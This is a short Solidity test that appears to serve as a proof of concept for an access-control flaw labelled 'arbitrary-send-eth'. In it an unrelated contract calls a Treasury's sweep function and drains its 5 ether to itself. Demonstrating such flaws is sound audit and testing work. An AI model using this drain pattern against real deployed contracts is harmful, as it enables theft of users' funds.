// SPDX-License-Identifier: Apache-2.0
// Proves: arbitrary-send-eth
pragma solidity 0.8.35;
import {Treasury} from "../src/Target.sol";

contract Stranger {
    function take(Treasury t) external { t.sweep(payable(address(this))); }
    receive() external payable {}
}

contract Proof {
    function test_stranger_empties_the_treasury() external {
        Treasury treasury = new Treasury();
        (bool ok, ) = address(treasury).call{value: 5 ether}("");
        require(ok);
        Stranger stranger = new Stranger();
        stranger.take(treasury);
        require(address(stranger).balance == 5 ether, "treasury is safe");
    }
}
